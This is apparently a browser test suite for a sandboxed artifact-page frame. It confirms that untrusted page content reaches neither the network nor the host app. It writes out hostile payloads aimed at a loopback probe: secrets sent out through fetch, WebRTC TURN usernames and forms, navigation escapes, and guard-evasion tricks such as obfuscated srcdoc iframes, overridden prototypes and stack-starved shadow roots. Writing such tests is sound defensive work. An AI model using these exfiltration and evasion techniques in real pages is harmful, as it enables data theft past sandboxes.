import {
  artifactDocument,
  artifactPageParts,
  artifactShell,
} from "@t3tools/tasks-contracts/artifactDocument";
import { ArtifactId, type ArtifactVersion } from "@t3tools/tasks-contracts/v1";
import { ArtifactFrame } from "@t3tools/tasks-web/artifactFrame";
import { describe, expect, it, vi } from "vite-plus/test";
import { commands } from "vite-plus/test/browser";

import {
  artifactHostScript,
  artifactPageBatches,
  loadPageScript,
  readHostMessage,
} from "../../../mobile/src/features/artifacts/artifactPageHost";
import { ENVIRONMENT_ID } from "../../test/fakeEnvironment";
import { render } from "../../test/render";

const LOOPBACK = "127.0.0.1";

async function openProbe() {
  const { port, udpPort } = await commands.openNetworkProbe();
  const origin = `${LOOPBACK}:${port}`;
  return {
    origin,
    /** The page with its placeholders pointed at this probe. */
    aim: (content: string) =>
      content.replaceAll("UDP_PROBE", `${LOOPBACK}:${udpPort}`).replaceAll("PROBE", origin),
    read: () => commands.readNetworkProbe(port),
    [Symbol.asyncDispose]: () => commands.closeNetworkProbe(port),
  };
}

const versionOf = (content: string): ArtifactVersion => ({
  artifactId: ArtifactId.make("artifact-1"),
  version: 1,
  content,
  data: '{"secret":"s3cret"}',
  state: null,
  summary: "",
  author: { kind: "bot", id: "bot:1", name: "Growth" },
  assets: [],
  createdAt: "2026-12-01T00:00:00.000Z",
});

type OnState = (patch: Record<string, unknown>) => void;

const inBrowser = (content: string, onState: OnState) =>
  render(
    <div style={{ display: "flex", width: 400, height: 300 }}>
      <ArtifactFrame
        environmentId={ENVIRONMENT_ID}
        title="Page"
        kind="html"
        page={{ version: versionOf(content), assets: {} }}
        annotating={false}
        onState={onState}
        onLink={() => {}}
        onSend={async () => {}}
        onPick={() => {}}
        onEscape={() => {}}
      />
    </div>,
  );

/** The phone's page: a window of its own that builds the frame from what the app hands over. */
async function onPhone(content: string, onState: OnState) {
  const secret = "secret-1";
  const { version, data, state } = versionOf("");
  const theme = { appearance: "light", variables: {} } as const;
  const parts = artifactPageParts({ version, content, data, state, assets: {}, theme });
  const batches = artifactPageBatches(parts, {});
  const phone = window.open("about:blank")!;
  const postMessage = (raw: string) => {
    const message = readHostMessage(raw, secret);
    if (message?.type === "state") onState(message.patch);
    if (message?.type === "batch")
      new Function("window", loadPageScript(batches.next().value ?? null))(phone);
  };
  Object.assign(phone, { ReactNativeWebView: { postMessage } });
  phone.document.write(artifactShell(theme, artifactHostScript(secret)));
  phone.document.close();
  return { [Symbol.asyncDispose]: async () => phone.close() };
}

/**
 * Runs the page in the real frame until it says it is done, then proves the probe was listening.
 * `staying` then asks the page whether it is still there: one that left would show an error by now.
 */
async function hitsOf(
  content: string,
  { staying = false, show = inBrowser as typeof inBrowser | typeof onPhone } = {},
) {
  await using probe = await openProbe();
  const onState = vi.fn<OnState>();
  await using _screen = await show(probe.aim(content), onState);
  await vi.waitFor(() => expect(onState).toHaveBeenCalled(), { timeout: 10_000 });
  // The app itself can reach it, so silence before this is the page's own.
  const before = await probe.read();
  await fetch(`http://${probe.origin}/control`);
  const after = await probe.read();
  expect(after.requests).toContain("/control");
  await callOut();
  if (staying) {
    const page = document.querySelector<HTMLIFrameElement>('iframe[title="Page"]');
    page?.contentWindow?.frames[0]?.postMessage("still there?", "*");
    await vi.waitFor(() => expect(onState).toHaveBeenCalledWith({ still: true }), {
      timeout: 10_000,
    });
  }
  // Read last: the page may report before its attempt is through, and has had its time by now.
  const last = await probe.read();
  return {
    connections: before.connections,
    packets: last.packets,
    requests: last.requests.filter((url) => url !== "/control"),
    reported: onState.mock.calls[0]?.[0],
  };
}

const MARKUP = `
<link rel="stylesheet" href="http://PROBE/link-stylesheet">
<link rel="preload" as="image" href="http://PROBE/link-preload">
<link rel="modulepreload" href="http://PROBE/link-modulepreload">
<link rel="prefetch" href="http://PROBE/link-prefetch">
<link rel="icon" href="http://PROBE/link-icon">
<link rel="manifest" href="http://PROBE/link-manifest">
<style>
  @import url("http://PROBE/css-import");
  @font-face { font-family: probe; src: url("http://PROBE/css-font"); }
  body { background-image: url("http://PROBE/css-background"); font-family: probe; }
</style>
<script src="http://PROBE/script"></script>
<script type="module" src="http://PROBE/script-module"></script>
<img src="http://PROBE/img" srcset="http://PROBE/img-srcset 1x">
<picture><source srcset="http://PROBE/picture"><img src="http://PROBE/picture-img"></picture>
<video src="http://PROBE/video" poster="http://PROBE/poster" autoplay></video>
<audio src="http://PROBE/audio" autoplay></audio>
<svg><image href="http://PROBE/svg-image" width="10" height="10"/><use href="http://PROBE/svg-use#a"/></svg>
<input type="image" src="http://PROBE/input-image">
<iframe src="http://PROBE/iframe"></iframe>
<object data="http://PROBE/object"></object>
<embed src="http://PROBE/embed">
<iframe srcdoc="<script>fetch('http://PROBE/nested-fetch')</script><img src='http://PROBE/nested-img'>"></iframe>
<p>text</p>`;

const SCRIPT = `<script>
addEventListener("load", async () => {
  const settled = [];
  const attempt = (name, run) =>
    settled.push(
      Promise.resolve()
        .then(run)
        .then(() => [name, "sent"], () => [name, "refused"]),
    );
  const failing = (target, ok) =>
    new Promise((resolve, reject) => {
      target.addEventListener(ok, resolve);
      target.addEventListener("error", reject);
    });
  const url = (path) => "http://PROBE/" + path;
  attempt("fetch", () => fetch(url("fetch?" + upArtifact.data.secret)));
  attempt("fetch-no-cors", () => fetch(url("fetch-no-cors"), { mode: "no-cors", keepalive: true }));
  attempt("xhr", () => {
    const request = new XMLHttpRequest();
    const done = failing(request, "load");
    request.open("GET", url("xhr"));
    request.send();
    return done;
  });
  attempt("websocket", () => failing(new WebSocket("ws://PROBE/websocket"), "open"));
  attempt("eventsource", () => failing(new EventSource(url("eventsource")), "open"));
  attempt("import", () => import(url("import")));
  attempt("image", () => {
    const image = new Image();
    const done = failing(image, "load");
    image.src = url("image");
    return done;
  });
  attempt("script", () => {
    const script = document.createElement("script");
    const done = failing(script, "load");
    script.src = url("script-element");
    document.head.append(script);
    return done;
  });
  attempt("worker", () => {
    const code = "importScripts('" + url("worker-import") + "');postMessage(1)";
    return failing(new Worker(URL.createObjectURL(new Blob([code]))), "message");
  });
  attempt("webrtc", () => {
    new RTCPeerConnection({ iceServers: [{ urls: "stun:UDP_PROBE" }] });
  });
  attempt("app", () => parent.parent.document.title);
  attempt("cookie", () => document.cookie);
  attempt("storage", () => localStorage.length);
  attempt("popup", () => {
    if (!open(url("popup"))) throw new Error("blocked");
  });
  navigator.sendBeacon(url("beacon"), "x");
  upArtifact.setState(Object.fromEntries(await Promise.all(settled)));
});
</script>`;

/**
 * The state goes first: a page that tries to leave shows an error page next, and that may drop
 * what it posts after the attempt.
 */
const leaving = (script: string) =>
  `<a id="link" href="http://PROBE/link" ping="http://PROBE/ping">out</a>
   <a id="blank" href="http://PROBE/blank" target="_blank">out</a>
   <a id="file" href="http://PROBE/download" download>out</a>
   <form id="form" action="http://PROBE/form"><input name="secret" value="s3cret"></form>
   <script>addEventListener("load", () => { upArtifact.setState({ tried: true }); try { ${script} } catch {} });</script>`;

/** What a frame would run: it asks a TURN server, which gets the secret as the user name. */
const CALL_OUT = `<script>
  const peer = new RTCPeerConnection({
    iceServers: [{ urls: "turn:UDP_PROBE?transport=udp", username: "s3cret", credential: "x" }],
  });
  peer.createDataChannel("out");
  peer.createOffer().then((offer) => peer.setLocalDescription(offer));
</script>`;

/** Adds that frame by script. The name is in two parts, as a page that hides it would write it. */
const ADD_FRAME = `
  const markup = ${JSON.stringify(CALL_OUT).replaceAll("</", "<\\/")};
  const addFrame = (place) => {
    const frame = document.createElement("iframe");
    frame["src" + "doc"] = markup;
    place.append(frame);
  };
  // The same frame out of an XML entity, where the name is spelled as a character reference.
  const addXmlFrame = (place) => {
    const text = (value) => value.replace(/[&<"]/g, (sign) => "&#" + sign.charCodeAt(0) + ";");
    const frame = '<iframe xmlns="http://www.w3.org/1999/xhtml" NAME="' + text(markup) + '"/>';
    const entity = text(frame).replace("NAME", "&#115;rcdoc");
    const xml = new DOMParser().parseFromString(
      '<!DOCTYPE r [<!ENTITY e "' + entity + '">]><r>&e;</r>', "application/xml");
    place.append(document.importNode(xml.querySelector("iframe"), true));
  };
  const addDiv = () => document.body.appendChild(document.createElement("div"));`;

/** Shadow roots that the page gets without the guard seeing them. */
const CLONED_ROOT = `
  const host = document.createElement("div");
  host.attachShadow({ mode: "open", clonable: true });
  const root = document.body.appendChild(host.cloneNode(true)).shadowRoot;`;
const MARKUP_ROOT = `
  const host = addDiv();
  host.setHTML('<div><template shadowroot' + 'mode="open"><p></p></template></div>', { sanitizer: {} });
  const root = host.firstChild.shadowRoot;`;
/** Attaches roots with less and less stack left, then keeps one that a frame stays in. */
const STARVED_ROOT = `
  const hosts = [];
  const attach = (host) => host.attachShadow({ mode: "open" });
  for (let step = 0; step < 6; step++) {
    let left = 2000;
    const spare = Array.from({ length: left }, () => document.createElement("div"));
    const spend = (host, ...rest) => attach(host);
    const dive = () => {
      try { dive(); } catch { if (left > 0) spend(spare[--left], ...new Array(step)); }
    };
    dive();
    hosts.push(...spare.filter((host) => host.shadowRoot));
  }
  for (const host of hosts) {
    document.body.append(host);
    host.shadowRoot.append(document.createElement("iframe"));
  }
  const useRoot = (add) => queueMicrotask(() => queueMicrotask(() => {
    const [kept, ...others] = hosts.filter((host) => host.shadowRoot.querySelector("iframe"));
    for (const host of others) host.remove();
    if (kept) add(kept.shadowRoot);
  }));`;

const FRAMES = [
  ["a frame", `addFrame(document.body);`],
  [
    "a frame, after replacing what could remove it",
    `Document.prototype.querySelectorAll = () => [];
     Element.prototype.remove = Element.prototype.replaceChildren = () => {};
     NodeList.prototype[Symbol.iterator] = function* () {};
     String.prototype.includes = () => false;
     Reflect.apply = () => {};
     addFrame(document.body);`,
  ],
  [
    "a frame in a closed shadow root nobody watches",
    `MutationObserver.prototype.observe = () => {};
     const root = document.body.appendChild(document.createElement("div")).attachShadow({ mode: "closed" });
     addFrame(root);`,
  ],
  [
    "a frame in a shadow root made from markup",
    `const host = document.body.appendChild(document.createElement("div"));
     window.fromInside = (node) => addFrame(node.parentNode);
     host.setHTMLUnsafe('<p><template shadowroot' + 'mode="closed"><img src="data:," onerror="fromInside(this)"></template></p>');`,
  ],
  [
    "a frame written as markup",
    `document.body.insertAdjacentHTML("beforeend", '<iframe src' + 'doc="' + markup.replaceAll('"', "&quot;") + '"></iframe>');`,
  ],
  ["a frame out of an XML entity", `addXmlFrame(document.body);`],
  ["a frame in a copied shadow root", `${CLONED_ROOT} addFrame(root);`],
  ["an XML frame in a copied shadow root", `${CLONED_ROOT} addXmlFrame(root);`],
  ["a frame in a shadow root from sanitized markup", `${MARKUP_ROOT} addFrame(root);`],
  ["an XML frame in a shadow root from sanitized markup", `${MARKUP_ROOT} addXmlFrame(root);`],
  ["a frame in a shadow root made on the last of the stack", `${STARVED_ROOT} useRoot(addFrame);`],
  [
    "an XML frame in a shadow root made on the last of the stack",
    `${STARVED_ROOT} useRoot(addXmlFrame);`,
  ],
] as const;

/** The page's own document in a bare frame, as a browser that has no Trusted Types runs it. */
async function packetsWithoutTrustedTypes(content: string) {
  await using probe = await openProbe();
  const { version, data, state } = versionOf("");
  const source = artifactDocument({
    version,
    data,
    state,
    content: probe.aim(content),
    assets: {},
    theme: { appearance: "light", variables: {} },
  });
  const enforced = "; require-trusted-types-for 'script'; trusted-types default";
  expect(source).toContain(enforced);
  const reported = Promise.withResolvers<void>();
  using _listener = listen((message) => {
    if (message?.upArtifact === "state") reported.resolve();
  });
  await using _screen = await render(
    <iframe title="Page" sandbox="allow-scripts" srcDoc={source.replace(enforced, "")} />,
  );
  await reported.promise;
  await callOut();
  return (await probe.read()).packets;
}

function listen(
  onMessage: (message: { readonly upArtifact?: string; readonly dark?: unknown } | null) => void,
) {
  const listener = (event: MessageEvent) => onMessage(event.data);
  window.addEventListener("message", listener);
  return { [Symbol.dispose]: () => window.removeEventListener("message", listener) };
}

/** What the page says about its top edge, where the phone's status bar lies over it. */
async function topOf(content: string) {
  const { version, data, state } = versionOf("");
  const theme = { appearance: "light", variables: { "--inset-top": "40px" } } as const;
  const source = artifactDocument({ version, content, data, state, assets: {}, theme });
  const reports: unknown[] = [];
  using _listener = listen((message) => {
    if (message?.upArtifact === "top") reports.push(message.dark);
    if (message?.upArtifact === "state") reports.push("done");
  });
  await using _screen = await render(
    <iframe title="Page" sandbox="allow-scripts" srcDoc={source} />,
  );
  await vi.waitFor(() => expect(reports).toContain("done"));
  return reports.slice(0, reports.indexOf("done")).at(-1);
}

/** The same frame made by the app gets through. It starts last, so an earlier one had its time. */
async function callOut() {
  await using control = await openProbe();
  await using _screen = await render(
    <iframe title="Control" sandbox="allow-scripts" srcDoc={control.aim(CALL_OUT)} />,
  );
  await vi.waitFor(async () => expect((await control.read()).packets).toBeGreaterThan(0), {
    timeout: 10_000,
  });
}

describe("an artifact's page", () => {
  it.each([
    ["in the browser", inBrowser],
    ["on the phone", onPhone],
  ])("reaches neither the network nor the app %s, whatever it tries", async (_name, show) => {
    const hits = await hitsOf(MARKUP + SCRIPT, { show });
    expect(hits.requests).toEqual([]);
    expect(hits.connections).toBe(0);
    expect(hits.packets).toBe(0);
    expect(Object.values(hits.reported ?? {})).not.toContain("sent");
    expect(Object.keys(hits.reported ?? {})).toHaveLength(14);
  });

  it.each([
    ["its own address", leaving(`location.href = "http://PROBE/location"`)],
    ["the document around it", leaving(`parent.location.href = "http://PROBE/parent"`)],
    [
      "a frame",
      `<script>${ADD_FRAME} upArtifact.setState({ tried: true }); addFrame(document.body);</script>`,
    ],
  ])("carries nothing out of the phone's page by %s", async (_name, content) => {
    const hits = await hitsOf(content, { show: onPhone });
    expect(hits).toMatchObject({ connections: 0, packets: 0, requests: [] });
  });

  it.each([
    ["its own address", `location.href = "http://PROBE/location?" + upArtifact.data.secret`],
    ["the holder of its policy", `parent.location.href = "http://PROBE/parent"`],
    ["the whole app", `top.location.href = "http://PROBE/top"`],
    ["a link", `document.getElementById("link").click()`],
    [
      "a link clicked with an event stopped before it is sent",
      // The bridge never sees this click, so only the policy holds the frame.
      `const event = new MouseEvent("click", { bubbles: true, cancelable: true });
       event.stopImmediatePropagation();
       document.getElementById("link").dispatchEvent(event)`,
    ],
    ["a new window", `document.getElementById("blank").click()`],
    ["a download", `document.getElementById("file").click()`],
    ["a form", `document.getElementById("form").submit()`],
    [
      "a refresh",
      `document.head.insertAdjacentHTML("beforeend", '<meta http-equiv="refresh" content="0;url=http://PROBE/refresh">')`,
    ],
  ])("carries nothing out by %s", async (_name, script) => {
    const hits = await hitsOf(leaving(script));
    expect(hits).toMatchObject({ connections: 0, packets: 0, requests: [] });
  });

  it("stays on screen and carries nothing out when it handles a link click itself", async () => {
    const hits = await hitsOf(
      `<div style="height: 2000px"></div>
       <a id="out" href="http://PROBE/link" ping="http://PROBE/ping">out</a>
       <a id="menu" href="#100%">menu</a>
       <script>
         addEventListener("message", (event) => {
           if (event.data === "still there?") upArtifact.setState({ still: true });
         });
         addEventListener("load", () => {
           const out = document.getElementById("out");
           out.addEventListener("click", (event) => event.stopImmediatePropagation());
           out.click();
           let thrown = null;
           const menu = document.getElementById("menu");
           menu.addEventListener("click", (event) => {
             try { event.stopPropagation(); event.preventDefault(); } catch (error) { thrown = String(error); }
           });
           scrollTo(0, 500);
           menu.click();
           upArtifact.setState({ scrollY, thrown });
         });
       </script>`,
      { staying: true },
    );
    expect(hits).toMatchObject({ connections: 0, packets: 0, requests: [] });
    expect(hits.reported).toEqual({ scrollY: 500, thrown: null });
  });

  const DARK_HEADER = `<header style="height:200px;background:linear-gradient(#111,#345)"></header>`;
  it.each([
    ["dark under a solid color", `html { background: #111 }`, "", true],
    [
      "dark under a dark gradient header",
      `html { padding: 0 } body { padding: 0 }`,
      DARK_HEADER,
      true,
    ],
    [
      "light under a light gradient",
      `html { background: linear-gradient(135deg, white, #cde) }`,
      "",
      false,
    ],
    [
      "light under a gradient that ends light at the top",
      `html { background: linear-gradient(to top, #111, white) }`,
      "",
      false,
    ],
    [
      "dark behind gradient letters",
      `html { padding: 0; background: #111 } body { padding: 0 }
       h1 { background: linear-gradient(white, #cde); -webkit-background-clip: text; color: transparent }`,
      `<h1>Title</h1>`,
      true,
    ],
    ["unknown without any color", `html { background: none }`, "", null],
  ])("tells the phone its top is %s", async (_name, css, body, dark) => {
    const page = `<style>${css}</style>${body}<script>
      addEventListener("load", () => requestAnimationFrame(() => requestAnimationFrame(() =>
        upArtifact.setState({ done: true }))));
    </script>`;
    expect(await topOf(page)).toBe(dark);
  });

  it("tells the phone when a dark header scrolls away from a light gradient page", async () => {
    const page = `<style>html { padding: 0; background: linear-gradient(white, #cde) } body { padding: 0 }</style>
      ${DARK_HEADER}<div style="height: 3000px"></div><script>
      const afterFrames = (run) => requestAnimationFrame(() => requestAnimationFrame(run));
      addEventListener("load", () => afterFrames(() => {
        scrollTo(0, 500);
        afterFrames(() => afterFrames(() => upArtifact.setState({ done: true })));
      }));
    </script>`;
    expect(await topOf(page)).toBe(false);
  });

  it.each(FRAMES)("calls nobody from %s", async (_name, script) => {
    const content = `<p>text</p><script>${ADD_FRAME}
      try { ${script} } catch {}
      upArtifact.setState({ tried: true });</script>`;
    expect(await hitsOf(content)).toMatchObject({ connections: 0, packets: 0, requests: [] });
    expect(await packetsWithoutTrustedTypes(content)).toBe(0);
  });
});
